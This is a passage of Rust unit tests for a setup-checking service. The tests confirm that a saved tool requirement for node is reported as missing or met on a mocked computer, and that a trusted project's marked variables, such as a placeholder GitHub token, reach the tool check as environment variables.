        let saved = std::fs::read_to_string(root.join(SETUP_FILE)).unwrap();
        assert!(saved.contains("\"tool\": \"node\"") && !saved.contains("\"variable\""), "{saved}");
        let checked = setup_check(app).await.unwrap();
        assert_eq!(checked["requirements"][0]["state"], "missing", "the played computer has no node");
    }

    /// A tool's check in a trusted project gets the project's variables marked as environment variables.
    #[tokio::test]
    async fn a_tools_check_gets_the_projects_marked_variables() {
        let dir = tempfile::tempdir().unwrap();
        let (app, _) = crate::app::tests::test_app(&dir.path().join("data"));
        let root = dir.path().join("repo");
        crate::services::project_env::tests::trusted_project(&app, &root, &["GH_PAT|secret|"], &[("GH_PAT", json!("ghp_1"))]);
        let played = crate::os::play(&app);
        played.set_session_var("PATH", "/usr/bin").program("node", |mut call| {
            call.print("v22.1.0\n");
            0
        });
        setup_save(&app, Setup { requirements: vec![Requirement { tool: String::from("node"), min: String::from("22"), ..Default::default() }] }, &crate::services::whole_files::Base::unchecked()).unwrap();
        let checked = setup_check(app).await.unwrap();
        assert_eq!(checked["requirements"][0]["state"], "met");
        assert_eq!(played.calls_of("node").pop().unwrap().var("GH_PAT"), Some("ghp_1"));
    }
}
